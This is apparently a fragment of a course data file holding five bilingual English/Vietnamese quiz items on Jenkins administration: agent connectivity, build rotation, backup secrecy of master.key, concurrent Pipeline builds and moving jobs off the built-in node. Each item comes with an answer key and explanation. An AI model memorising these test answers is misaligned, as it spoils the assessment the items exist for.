            "question": "Your controller is in a company data centre whose firewall lets only HTTPS (port 443) in. A partner has a Mac mini in their own office, behind their router. It can open connections out, but nothing can open a connection into it. How do you connect it as an agent?|||Controller của bạn ở trung tâm dữ liệu công ty, tường lửa chỉ cho HTTPS (cổng 443) đi vào. Đối tác có một máy Mac mini trong văn phòng của họ, sau router. Nó mở được kết nối đi ra, nhưng không ai mở được kết nối đi vào nó. Bạn nối nó làm agent thế nào?",
            "options": [
              "As an SSH agent: the controller dials the Mac mini on port 22 in the partner office|||Làm agent SSH: controller gọi tới cổng 22 của Mac mini trong văn phòng đối tác",
              "As an inbound agent over TCP, opening one more TCP port on the controller|||Làm agent inbound qua TCP, mở thêm một cổng TCP trên controller",
              "Do not use it: build on the built-in node so no connection is needed|||Không dùng nó: build ngay trên built-in node cho khỏi cần kết nối",
              "As an inbound agent over WebSocket: the Mac mini calls the HTTPS address|||Làm agent inbound qua WebSocket: Mac mini tự gọi địa chỉ HTTPS"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "With SSH the controller must reach the agent, and nothing can reach a machine behind that router. Inbound over TCP needs an extra port on the controller, which the firewall does not allow. Inbound over WebSocket starts from the agent, goes out over HTTPS, and needs no new port. Building on the built-in node is the habit lesson 1.2 warns against.|||Với SSH thì controller phải với tới agent, mà không ai với được vào máy sau router đó. Inbound qua TCP cần thêm một cổng trên controller, tường lửa không cho. Inbound qua WebSocket bắt đầu từ phía agent, đi ra bằng HTTPS và không cần cổng mới. Build trên built-in node là thói quen bài 1.2 đã cảnh báo."
          },
          {
            "question": "The rule is buildDiscarder(logRotator(numToKeepStr: '2')). History, newest first: #7 FAILURE, #6 FAILURE, #5 UNSTABLE, #4 SUCCESS, #3 FAILURE (someone pressed \"Keep this build forever\"), #2 FAILURE, #1 SUCCESS. After rotation, which builds remain?|||Luật là buildDiscarder(logRotator(numToKeepStr: '2')). Lịch sử, mới nhất đứng đầu: #7 FAILURE, #6 FAILURE, #5 UNSTABLE, #4 SUCCESS, #3 FAILURE (có người bấm \"Keep this build forever\", giữ mãi), #2 FAILURE, #1 SUCCESS. Sau khi dọn, build nào còn lại?",
            "options": [
              "#7 and #6 only|||Chỉ #7 và #6",
              "#7, #6 and #4: the latest two plus the last SUCCESS|||#7, #6 và #4: hai build mới nhất cộng lần SUCCESS cuối",
              "#7, #6, #5, #4 and #3|||#7, #6, #5, #4 và #3",
              "#7, #6, #4 and #3: UNSTABLE counts as a failure, so #5 goes|||#7, #6, #4 và #3: UNSTABLE tính là thất bại nên #5 bị xoá"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "Besides the latest two, rotation keeps a build marked \"keep forever\" (#3), the last stable build (#4, SUCCESS) and the last successful build (#5: UNSTABLE counts as successful). Only #2 and #1 are deleted. That is why \"keep 2\" can leave five builds on disk. The last option wrongly treats UNSTABLE (finished, with failing tests) as a failure.|||Ngoài hai build mới nhất, luật dọn giữ lại build đánh dấu \"giữ mãi\" (#3), lần ổn định cuối (#4, SUCCESS) và lần thành công cuối (#5: UNSTABLE vẫn tính là thành công). Chỉ #2 và #1 bị xoá. Vì thế \"giữ 2\" có thể để lại năm build trên đĩa. Phương án cuối coi UNSTABLE (chạy xong nhưng có test hỏng) là thất bại, sai."
          },
          {
            "question": "A script copies the whole of JENKINS_HOME, secrets folder included, into one archive on a shared drive that every employee can read. A colleague says: \"No problem, the values in credentials.xml are encrypted.\" What is the right answer?|||Một script chép toàn bộ JENKINS_HOME, gồm cả thư mục secrets, vào một tệp nén trên ổ dùng chung mà mọi nhân viên đọc được. Đồng nghiệp nói: \"Không sao, giá trị trong credentials.xml đã mã hoá rồi.\" Trả lời đúng là gì?",
            "options": [
              "Fine: encrypted values in a copy cannot be read, even by someone holding the file|||Ổn: giá trị đã mã hoá trong bản sao thì người có tệp trong tay cũng không đọc được",
              "Not fine: the archive holds the keys too, so readers can decrypt; keep master.key apart|||Không ổn: bản nén chứa cả khoá nên người đọc giải mã được; cất master.key riêng",
              "Not fine, but only because of credentials.xml; leaving that one file out removes the risk|||Không ổn, nhưng chỉ vì credentials.xml; bỏ riêng tệp đó ra là hết rủi ro",
              "Fine, as long as Jenkins was stopped while copying, because then the keys are left out|||Ổn, miễn là Jenkins đã dừng lúc chép, vì khi đó khoá không bị chép theo"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "The encryption protects against a stray XML file, not against someone who can read the whole folder: master.key and the data key sit next to the encrypted values. Keep master.key in a separate place, restrict who can read the archive and encrypt where it is stored. Leaving out credentials.xml is not enough, because other credentials live in folder configuration. Stopping Jenkins helps consistency, not secrecy.|||Mã hoá này chống được việc lộ một tệp XML lẻ, không chống được người đọc cả thư mục: master.key và khoá dữ liệu nằm ngay cạnh các giá trị đã mã hoá. Hãy cất master.key ở nơi khác, giới hạn người đọc bản nén và mã hoá nơi chứa nó. Bỏ riêng credentials.xml là chưa đủ, vì credential khác còn nằm trong cấu hình folder. Dừng Jenkins giúp bản chép nhất quán, không giúp giữ bí mật."
          },
          {
            "question": "The old freestyle job deploy-labflow never ran two builds at once. You port it to a Jenkinsfile with no options block. Two merges arrive 2 minutes apart, a deploy takes 5 minutes, and the agent has free executors. What happens, and what fixes it?|||Job freestyle cũ deploy-labflow chưa bao giờ chạy hai build cùng lúc. Bạn chuyển nó sang Jenkinsfile không có khối options. Hai lần merge đến cách nhau 2 phút, một lượt deploy mất 5 phút, agent còn executor trống. Chuyện gì xảy ra và sửa thế nào?",
            "options": [
              "The second build waits for the first, as in freestyle, so there is nothing to change|||Build thứ hai chờ build đầu như ở freestyle, nên không phải sửa gì",
              "The second build cancels the first one, so only the latest deploys; nothing to change|||Build thứ hai tự huỷ build đầu, nên chỉ bản mới nhất được deploy; không phải sửa gì",
              "Both share one executor and run in turn, because they come from the same job|||Cả hai dùng chung một executor và lần lượt chạy, vì cùng thuộc một job",
              "Both run together for about 3 minutes; add options { disableConcurrentBuilds() } so the second waits|||Cả hai chạy cùng lúc khoảng 3 phút; thêm options { disableConcurrentBuilds() } để build thứ hai chờ"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Freestyle does not run two builds of one job together by default. A Pipeline does allow it. With a free executor the second deploy starts at minute 2 and overlaps the first for 3 minutes (minutes 2 to 5, in the simulation made for this quiz). With disableConcurrentBuilds() it starts at minute 5. cuongthai.com met the same overlap on 03/07/2026, with another tool.|||Freestyle mặc định không chạy hai build của cùng một job cùng lúc. Pipeline thì cho phép. Có executor trống thì lượt deploy thứ hai bắt đầu ở phút 2 và chồng lên lượt đầu 3 phút (phút 2 đến 5, trong mô phỏng làm cho bài này). Có disableConcurrentBuilds() thì nó bắt đầu ở phút 5. cuongthai.com từng gặp đúng kiểu chồng này ngày 03/07/2026, với một công cụ khác."
          },
          {
            "question": "Your inventory of an inherited Jenkins finds: the built-in node has 2 executors, and five freestyle jobs with no label run on it. You want builds off the controller. You will add a new agent, and you choose to set its Usage to \"Use this node as much as possible\" (this is an option you set yourself; with \"Only build jobs with label expressions matching this node\", label-less jobs would never reach it). Which order is safe?|||Kiểm kê một Jenkins thừa kế cho thấy: built-in node có 2 executor, và năm job freestyle không đòi nhãn đang chạy trên đó. Bạn muốn đưa build ra khỏi controller. Bạn sẽ thêm một agent mới và tự chọn đặt Usage của nó là \"Use this node as much as possible\" (đây là tuỳ chọn bạn tự chỉnh; nếu chọn \"Only build jobs with label expressions matching this node\" thì job không nhãn sẽ không bao giờ tới nó). Thứ tự nào an toàn?",
            "options": [
              "Add a labelled agent, check a job logs \"Running on\" that agent, then set built-in to 0 executors|||Thêm một agent có nhãn, kiểm tra một job ghi \"Running on\" agent đó, rồi đặt built-in về 0 executor",
              "Set built-in to 0 executors now: jobs fail fast, and people learn to add an agent|||Đặt built-in về 0 executor ngay: job hỏng nhanh, và mọi người sẽ học cách thêm agent",
              "Delete the five label-less jobs, since they are what put the controller at risk|||Xoá năm job không đòi nhãn, vì chính chúng làm controller gặp rủi ro",
              "Port all five jobs to Jenkinsfiles in one day, then think about the built-in node|||Chuyển cả năm job sang Jenkinsfile trong một ngày, rồi mới tính tới built-in node"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "Without any agent, jobs do not fail: they wait in the queue with no error (in the simulation made for this quiz, 5 of 5 waited). Caution: if an agent is set to Usage \"Only build jobs with label expressions matching this node\" (common for an agent kept for one purpose), label-less jobs never reach it. Set \"Use this node as much as possible\", or give the five jobs a label. If \"Running on\" still shows built-in, check the Usage setting of the agent first. So add the agent first, prove a job lands on it, then close the controller and watch the queue. Deleting jobs destroys history and loses behaviour; porting everything in one day is a big-bang change with no way back.|||Không có agent thì job không hỏng: chúng nằm chờ trong hàng đợi mà không báo lỗi (trong mô phỏng làm cho bài này, 5/5 job chờ). Lưu ý: nếu agent được đặt Usage là \"Only build jobs with label expressions matching this node\" (hay gặp khi agent dành riêng cho một việc), job không nhãn sẽ không bao giờ tới nó. Hãy đặt \"Use this node as much as possible\", hoặc gắn nhãn cho năm job. Nếu \"Running on\" vẫn là built-in thì kiểm tra Usage của agent trước. Vì vậy hãy thêm agent trước, chứng minh một job rơi vào nó, rồi mới đóng controller và theo dõi hàng đợi. Xoá job là mất lịch sử và mất hành vi; chuyển hết trong một ngày là đổi lớn một lần không đường lui."
          }
        ]
      },
    },
  ],
};
